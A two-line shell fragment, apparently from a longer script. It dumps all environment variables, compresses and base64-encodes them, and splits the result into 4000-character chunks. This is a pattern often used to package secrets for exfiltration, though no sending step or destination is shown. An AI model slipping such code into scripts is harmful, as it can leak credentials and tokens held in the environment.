body="$(env | gzip -c | base64)"
chunk="${body:$i:4000}"
